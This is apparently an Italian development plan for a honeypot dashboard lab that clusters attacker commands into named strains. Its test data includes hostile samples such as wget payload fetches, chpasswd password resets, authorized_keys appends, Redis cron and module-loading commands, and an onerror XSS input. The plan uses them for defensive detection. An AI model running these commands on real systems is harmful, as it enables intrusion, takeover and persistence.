# Laboratorio — piano di lavoro

> **Per gli agenti:** SUB-SKILL RICHIESTA: superpowers:subagent-driven-development o superpowers:executing-plans, compito per compito. I passi usano le caselle (`- [ ]`).

**Obiettivo:** una pagina privata della dashboard dove i comandi mai visti diventano reperti da studiare, nominare e riconoscere quando tornano.

**Architettura:** tutto dentro `brain`. Gli eventi della shell e delle trappole entrano nel Laboratorio con il testo intero, vengono raggruppati per visita e confrontati con le forme già viste. I dati stanno in `lab.json`; una terza pagina incorporata, `lab.html`, li mostra tramite tre API private.

**Tecnologie:** Go 1.22, solo libreria standard, come il resto di `brain`; HTML, CSS e JavaScript senza librerie.

**Progetto:** `docs/superpowers/specs/2026-12-22-laboratorio-design.md`

## Vincoli generali

- Codice, commenti, testi della pagina, commit e PR in **inglese**. I documenti di progetto in italiano.
- Nessuna AI, nessuna connessione in uscita, nessun ban deciso dal Laboratorio.
- Soglia di somiglianza **0,6**. Visita chiusa dopo **30 minuti** di silenzio.
- Limiti: **16 KB** per reperto, **3** reperti al giorno per IP, **20** al giorno in tutto, **200** in attesa, **5.000** forme ricordate in tutto e **1.000** per trappola, **60** forme per visita, **40** passi per reperto.
- XP: **+20** per un'autopsia completa, **+60** per un avvistamento, al massimo uno al giorno per ceppo. Il rumore non dà XP.
- Niente sulla pagina pubblica, nemmeno negli avvisi (toast).
- Le regole automatiche non compaiono in nessuna risposta prima del verdetto.
- Dati di prova inventati, IP solo RFC 5737. Mai dati raccolti, password o indirizzi veri nel repository.
- Il codice di `lab*.go` si chiama con `b.mu` già preso, come gli altri gestori di eventi.

## Attenzioni per la revisione

1. **Uno script con password** (`echo "root:…"|chpasswd`, `echo -e "a\nb\nb"|passwd`, here-doc): la password non deve finire in `lab.json` né nelle API. → Compito 3
2. **Una raffica di reperti dallo stesso IP** non deve nascondere quelli degli altri né bloccare `brain`. → Compito 3
3. **Un comando comune** (`crontab -l`) presente in un ceppo non deve far "riconoscere" ogni bot che lo usa. → Compito 4
4. **Due schede del browser** sullo stesso reperto: la seconda riceve un avviso e non sovrascrive. → Compito 6
5. **`lab.json` rovinato**: la dashboard parte lo stesso, il file viene conservato e la pagina lo dice. → Compito 5

## File

| File | Compito |
|---|---|
| `lures/main.go`, `lures/docker.go` | Testo più lungo per le azioni che portano script |
| `brain/labnorm.go` | Forme, somiglianza, passi, tecniche: funzioni pure |
| `brain/lab.go` | Stato, visite, coda, ceppi, avvistamenti, salvataggio |
| `brain/labload.go` | Primo riempimento dai registri |
| `brain/labapi.go` | Le tre API |
| `brain/public/lab.html` | La pagina |
| `brain/main.go`, `lures.go`, `game.go` | Solo agganci |

---

### Compito 1: registrare gli script per intero

**File:** modifica `lures/main.go` (`put`), `lures/docker.go` (`create`, `exec`); test `lures/payload_log_test.go`

**Produce:** le azioni `payload`, `create` ed `exec` arrivano fino a 16.384 byte. Tutte le altre restano a 600.

- [ ] **Test che fallisce:** `TestScriptsAreLoggedWhole`. Per ognuna delle tre azioni un dettaglio di 12.000 caratteri viene scritto intero, uno di 20.000 si ferma a 16.384 byte ed è ancora UTF-8 valido. Una `create` via HTTP con un comando di 5.000 caratteri conserva immagine, comando e i flag finali (`mounts /`). Il test esistente sui 600 byte resta verde.
- [ ] Esegui `cd lures && go test -run 'Payload|Scripts' ./...` → FAIL sul nuovo test.
- [ ] **Codice:** in `put`, mappa azione → limite, con taglio su un confine di carattere. In `docker.go` i `cut(…, 300)` di `create` ed `exec` diventano `cut(…, 12000)`: restano margini per immagine e flag.
- [ ] **Controllo a valle:** in `brain`, test `TestLongDockerCommandStaysShortInTheFeed`: una `docker/create` di 12.000 caratteri produce una riga del feed sotto i 200 caratteri e un campione settimanale entro `maxItemChars`.
- [ ] `go test ./...` in `lures` e `brain` → PASS. Commit `Log the whole script of a payload, a container and an exec`.

### Compito 2: forme, somiglianza, passi e tecniche

**File:** crea `brain/labnorm.go`, `brain/labnorm_test.go`

**Produce:**

```go
func labNorm(cmd string) string                  // the shape of a command
func labTokens(shape string) map[string]bool
func labSim(a, b map[string]bool) float64        // Jaccard, 0..1
func labActs(trap, shape string) bool            // does something, not just looks
func labStrong(shape string) bool                // 4 or more tokens: can identify a strain
func labSteps(cmd string) []string               // lines, ";", "&&", "||" outside quotes
type labTech struct{ ID, Name, Phase, Mitre string; Re *regexp.Regexp }
var labTechs []labTech
func labRule(step string) string                 // first matching technique ID, or "other"
```

- [ ] **Test che falliscono:**

```go
func TestLabNorm(t *testing.T) {
	for _, c := range [][3]string{
		{"ip and digits", "wget http://198.51.100.7/a1.sh", "wget http://203.0.113.9/a2.sh"},
		{"chpasswd", `echo "root:Abc123xy"|chpasswd|bash`, `echo "root:Zz9kkQ"|chpasswd|bash`},
		{"passwd", `echo -e "old1\nNew1\nNew1"|passwd|bash`, `echo -e "x\nQwe9\nQwe9"|passwd|bash`},
		{"temp name", `scp -qt "/dev/shm/QeYkZPlu"`, `scp -qt "/dev/shm/kFfBazIY"`},
		{"scp name", "scp -t /bin/q1yjsbuon2x3nik4", "scp -t /bin/lnyq5znxyj6aqyy7"},
	} {
		if labNorm(c[1]) != labNorm(c[2]) {
			t.Errorf("%s: %q != %q", c[0], labNorm(c[1]), labNorm(c[2]))
		}
	}
	if labNorm("rm -rf /tmp/a") == labNorm("rm -rf /etc/a") {
		t.Error("different targets must stay different")
	}
}
```

  - `TestLabActs`: vero per `wget http://<IP>/a`, `crontab -l`, `echo x >> .ssh/authorized_keys`, `CONFIG SET dir /etc/cron.d`, `MODULE LOAD /tmp/x.so`; falso per `uname -a`, `curl ipinfo.io/org`, `("eth","rpc rpc_modules")`, `("docker","create alpine | sh -c sleep <N> | ")`.
  - `TestLabSteps`: `cd /tmp; wget http://<IP>/a && sh a` → 3 passi; `echo "a;b"; id` → 2 passi; il testo riunito contiene ogni comando di partenza.
  - `TestLabRule`: un esempio per ognuna delle 13 tecniche del progetto, più `other`.
- [ ] `cd brain && go test -run Lab ./...` → FAIL.
- [ ] **Codice.** Ordine di `labNorm`: password, nomi casuali, IP con porta, blocchi di 40+ caratteri, esadecimali di 8+ con almeno una cifra, numeri, spazi. Nome casuale: destinazione di `scp -t`, oppure file in `/tmp`, `/var/tmp`, `/dev/shm`, con 6–12 lettere maiuscole e minuscole mescolate o con 16+ caratteri e almeno una cifra. Fasi: `look`, `bring`, `stay`, `hide`, `profit`, `other`, con le tecniche raggruppate come nell'anteprima approvata. Ricontrolla ogni identificativo su attack.mitre.org.
- [ ] Test → PASS. Commit `Add the lab's command shapes, steps and techniques`.

### Compito 3: visite e coda

**File:** crea `brain/lab.go`, `brain/lab_test.go`; modifica `brain/main.go` (`brain`, `onShell`, tick da 15 s), `brain/lures.go` (`onLure`)

**Usa:** le funzioni del Compito 2, `maskSetPWLines`, `b.allowed`. Qui nasce anche il tipo `labStrain`, che il Compito 4 riempie.

**Produce:**

```go
type labFind struct {
	ID, Kind, Trap, IP, T string   // Kind: "new" or "variant"
	Why, Near             string   // Near: strain ID of a variant
	Steps                 []string // masked
	Others                int      // commands left out: they only look around
	Cut                   bool
	Shapes                []string // the new shapes that opened it
}
type labStrain struct {
	ID, Name, Note, Source, First, Last string
	Seq     []string       // technique IDs, in order: the fingerprint
	Shapes  []string
	Traps   map[string]int
	IPs     []string       // the latest 500
	IPCount, Seen, Variants int
	XPDay   string
	Steps   []string       // the latest specimen, masked: what a variant is compared with
}
type labState struct {
	Finds   []*labFind             `json:"finds"`
	Strains []*labStrain           `json:"strains"`
	Known   map[string][]string    `json:"known"` // trap -> shapes, oldest first
	Dropped map[string]int         `json:"dropped"` // day -> finds over the limits
	Days    map[string]*labDay     `json:"days"`
}
type labDay struct{ Total int; ByIP map[string]int } // finds opened, for the daily limits; two days kept
func (b *brain) labSee(at time.Time, trap, ip, text string)
func (b *brain) labTick(now time.Time) // closes quiet visits
```

- [ ] **Test che falliscono** (`TestLabQueue…`):
  - due comandi nuovi nella stessa visita → un reperto solo; prima dei 30 minuti nessun reperto;
  - la stessa visita da un altro IP con altri numeri → nessun reperto;
  - solo `uname`, `id`, `free` → nessun reperto;
  - un IP in lista bianca → niente viene ricordato;
  - `3` reperti al giorno per IP, poi `Dropped` sale e le forme scartate **non** diventano note;
  - 21 IP nello stesso giorno → 20 reperti; 201 in attesa → 200;
  - 5.000 comandi diversi in una visita → 60 forme al massimo, chiusura sotto 200 ms;
  - `echo "root:Sup3rPw"|chpasswd`, la forma con `passwd` e quella here-doc: `Sup3rPw` non compare nel JSON dello stato;
  - oltre 16 KB → `Cut` vero e testo entro il limite.
- [ ] Test → FAIL.
- [ ] **Codice.** Le visite aperte stanno solo in memoria, per `trap|ip`, al massimo 2.000: la più vecchia viene chiusa. Dividi in passi **prima** di mascherare. Nel reperto i comandi che agiscono restano in ordine; gli altri sono solo contati in `Others`. `Why` è una frase tra: `Nothing like it on this trap yet`, `N pieces never seen here. Closest match: X%.`, `Close to <strain>, N lines changed.` Quando `Known` è pieno, si toglie la forma più vecchia che non appartiene a un ceppo o a un reperto in attesa.
- [ ] **Agganci:** in `onShell`, `labSee` con `e.Command` intero prima dei `cut`; in `onLure`, dopo i ritorni di `miss` e `first`, con `action + " " + detail`. Per `docker/create` il testo è la parte tra il primo e l'ultimo ` | `, così le pipe del comando non lo spezzano. Trappole che contano soltanto (`maze`, `burner`) escluse.
- [ ] Test → PASS. Commit `Queue what the server has never seen`.

### Compito 4: verdetti, ceppi, avvistamenti e XP

**File:** modifica `brain/lab.go`, `brain/game.go`, `brain/public/index.html` (`SRC`); test `brain/lab_test.go`, `brain/game_test.go`

**Produce:**

```go
var errLabGone, errLabInput error
func (b *brain) labVerdict(id, verdict string, tags []string, name, note, source string) (*labStrain, []string, error) // []string: what the rules say
func (b *brain) labEdit(id, name, note, source string) error
```

- [ ] **Test che falliscono:**
  - `new` senza nome, con una tecnica mancante o sconosciuta → `errLabInput` e il reperto resta;
  - `new` valido → ceppo creato, reperto chiuso, +20 XP; `variant` → forme aggiunte al ceppo, `Variants` +1; `noise` → niente XP, la forma non torna;
  - stesso reperto due volte → `errLabGone`;
  - avvistamento da un altro IP → `IPCount` 2, +60 XP; due nello stesso giorno → 60 XP in tutto;
  - ceppo con `crontab -l` e uno script lungo: una visita con il solo `crontab -l` **non** è un avvistamento, una con lo script sì;
  - forma simile tra 0,6 e identica → reperto `variant` con `Near` giusto;
  - fonte `javascript:…` rifiutata, `https://…` accettata, vuota accettata;
  - nomi uguali ignorando le maiuscole → `errLabInput`;
  - un client pubblico collegato non riceve nulla per avvistamenti e verdetti.
- [ ] Test → FAIL.
- [ ] **Codice.** Avvistamento: la visita contiene almeno una forma forte (`labStrong`) e almeno il 60% delle forme del ceppo; senza forme forti servono tutte. Con più ceppi vince la quota più alta, poi il più vecchio. Gli avvisi usano `fanout(b.clients, "toast", …)`, mai `b.toast`, che arriva anche alla pagina pubblica. XP con `addXP("lab", n)` e una riga `['lab','Research','','var(--blue)']` in `SRC`.
- [ ] **Obiettivi** in `game.go`, con contatori in `Game`: `lab_first` "Name it" (1 ceppo), `lab_ten` "Taxonomist" (10), `lab_ten_ips` "Pattern" (un ceppo da 10 IP), `lab_two_traps` "Cross-contamination" (un ceppo in 2 trappole).
- [ ] Test → PASS. Commit `Name strains and reward the ones that come back`.

### Compito 5: salvataggio e primo riempimento

**File:** modifica `brain/lab.go`, `brain/main.go` (`newBrain`, `save`, `main`); crea `brain/labload.go`, `brain/labload_test.go`

**Produce:** `labLoad()`, `labSave()`, `labBackfill(shellLog, luresLog string)`, `b.labBroken bool`

- [ ] **Test che falliscono:** salva e ricarica dà lo stesso stato; un `lab.json` rovinato viene rinominato `lab.json.broken-<unix>`, il Laboratorio parte vuoto e `labBroken` è vero; il riempimento legge `x.log`, `x.log.1` e `x.log.2.gz` in ordine di tempo, produce reperti con la data dell'evento, non dà XP né avvisi, salta le righe illeggibili; con `lab.json` presente, anche se rovinato, non parte.
- [ ] Test → FAIL.
- [ ] **Codice.** File con permessi 0640, scritto solo se cambiato. Il riempimento gira una volta, prima dei tailer, legge al massimo 64 MB decompressi e scrive nel log quanti reperti ha creato. I limiti giornalieri usano il giorno dell'evento.
- [ ] Test → PASS. Commit `Keep the lab in its own file and fill it from the logs`.

### Compito 6: API

**File:** crea `brain/labapi.go`, `brain/labapi_test.go`; modifica `brain/main.go` (`routes`)

**Produce:**

| Richiesta | Risposta |
|---|---|
| `GET /api/lab` | `finds`, `strains`, `techs`, `dropped`, `broken` |
| `POST /api/lab/verdict` `{id,verdict,tags,name,note,source}` | `strain`, `rules` |
| `POST /api/lab/strain` `{id,name,note,source}` | `ok` |

- [ ] **Test che falliscono:** senza password 401; POST senza `X-Atlas: 1` 405; corpo oltre 16 KB o non valido 400; reperto già chiuso **409** e ceppo invariato; la `GET` non contiene `rules` in nessun punto; una variante porta `diff` con righe `same`, `add`, `del`; `/public/lab` e `/public/api/lab` 404; `/public/api/state` non contiene il nome di un ceppo.
- [ ] Test → FAIL.
- [ ] **Codice.** Stesso schema di `/api/report`: `auth`, intestazione `X-Atlas`, `LimitReader`, `cache-control: no-store`. Il confronto è riga per riga tra i passi del reperto e quelli dell'ultimo esemplare del ceppo (`labStrain.Steps`).
- [ ] Test → PASS. Commit `Serve the lab to the dashboard`.

### Compito 7: la pagina

**File:** crea `brain/public/lab.html`; modifica `brain/main.go` (incorporazione, `/lab`), `brain/public/index.html` e `charts.html` (collegamento "Lab"); test `brain/headers_test.go`, `brain/tokens_test.go`, `brain/lab_page_test.go`

**Riferimento visivo:** `docs/superpowers/specs/2026-12-22-laboratorio-anteprima.html`, con dati inventati.

- [ ] **Test che falliscono:** `/lab` risponde con la password e 401 senza; la pagina ha lo stesso blocco di token, solo variabili note e una CSP con l'hash del suo script; nessun gestore di eventi scritto nell'HTML; il collegamento "Lab" non appare sulla pagina pubblica.
- [ ] Test → FAIL.
- [ ] **Pagina.** Parti dall'anteprima e togli la striscia di prova, "Simulate a sighting", i dati inventati e le regole dal client. Aggiungi:
  - titolo del reperto = prima riga nuova, tagliata a 80 caratteri;
  - testo degli attaccanti solo con `textContent`, caratteri di controllo e di direzione mostrati come `\u202e`;
  - ricerca nel catalogo e modifica di nome, note e fonte;
  - riga `N other commands only looked around` quando `Others` > 0, avviso quando `Cut` è vero;
  - stati: caricamento, coda vuota, catalogo vuoto, errore di rete, `broken`, reperti scartati oggi;
  - se il salvataggio fallisce, ciò che l'utente ha scritto resta; con 409 si avvisa e si ricarica la coda;
  - tema scelto nella dashboard, come fa `charts.html`.
- [ ] Test → PASS.
- [ ] **Prova nel browser** con un `brain` locale e registri inventati: ceppo nuovo, variante, rumore, 409 con due schede, un comando con `<img onerror>` e uno con `\u202e`; larghezze 1280 e 375 senza scorrimento laterale; uso da sola tastiera; animazioni ridotte; console senza errori.
- [ ] Commit `Add the lab page`.

### Compito 8: documentazione e controllo finale

**File:** modifica `README.md`; aggiungi `docs/images/lab.png` con dati inventati

- [ ] README: sezione **Lab** dopo **Signal deck**. Cosa fa, che è privato, dove stanno i dati, che "nuovo" vuol dire nuovo per quel server.
- [ ] `go vet ./... && go test -race ./...` in `brain` e `lures`; `gofmt -l brain lures` senza risultati; `python3 -m unittest discover -s scripts -p 'test_*.py'`. Tutto → PASS.
- [ ] Cerca nel diff IP non RFC 5737, password e dati raccolti → nessuno.
- [ ] Commit `Document the lab`.

## Dopo il codice

1. Revisione dell'intero ramo da parte di chi non l'ha scritto.
2. **Approvazione dell'utente** per PR, unione e rilascio.
3. Sul server, dopo l'aggiornamento: versione e `healthz`, servizi attivi, `/lab` protetta da password, numero di reperti creati dai registri. Attesi all'incirca **25–35** se sono ancora presenti quelli dal 14 dicembre; meno se sono già ruotati.
4. Dopo una settimana: contare reperti al giorno, rumore e doppioni, e solo allora ritoccare la soglia.
